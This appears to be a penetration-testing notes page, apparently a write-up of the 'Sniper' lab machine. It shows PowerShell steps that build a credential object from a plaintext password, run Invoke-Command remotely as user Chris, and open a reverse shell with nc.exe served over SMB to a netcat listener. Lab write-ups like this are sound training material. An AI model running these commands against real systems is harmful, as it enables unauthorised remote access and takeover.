---
description: >-
  Windows PowerShell pivoting notes for port forwarding, proxying traffic, tunneling
  through compromised hosts, and testing internal network reachability.
icon: check-to-slot
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Windows Pivoting (PowerShell)

### PowerShell

We launched PowerShell on our attack machine:

```bash
powershell
```

We have now recovered the Windows environment name with the `hostname` command, and have confirmed that the hotel name is `Sniper`.

```powershell
hostname
```

Next, we created a variable for the user `Chris` and another for the password using `ConvertTo-SecureString`:

```powershell
$user = "Sniper/Chris"
```

```powershell
$password = ConvertTo-SecureString '36mEAhz/B8xQ~2VM' -AsPlainText -Force
```

So, we have created a `PSCredential` object to be able to execute commands at a distance on the machine:

```bash
$cred = New-Object System.Management.Automation.PSCredential($user, $password)
```

**Executing remote commands:**/
We have now used the following command to execute `whoami` remotely and validate the accesses:

```powershell
Invoke-Command -Credential $cred -ComputerName Sniper -ScriptBlock {whoami}
```

* This allowed us to confirm that we were indeed connected as **Chris**.

<figure><img src="../../.gitbook/assets/{C164E196-15F9-47E9-8181-332E588D62FD}.png" alt=""><figcaption></figcaption></figure>

**Reverse shell :**/
To gain full access to the system, we set up a listener on port 4444:

```bash
rlwrap nc -nlvp 4444
```

Next, we ran a reverse shell using `nc.exe` from our SMB server:

{% code overflow="wrap" %}
```powershell
Invoke-Command -Credential $cred -ComputerName Sniper -ScriptBlock {//10.10.14.3/share/nc.exe -e cmd 10.10.14.3 4444}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2491).png" alt="" width="563"><figcaption></figcaption></figure>
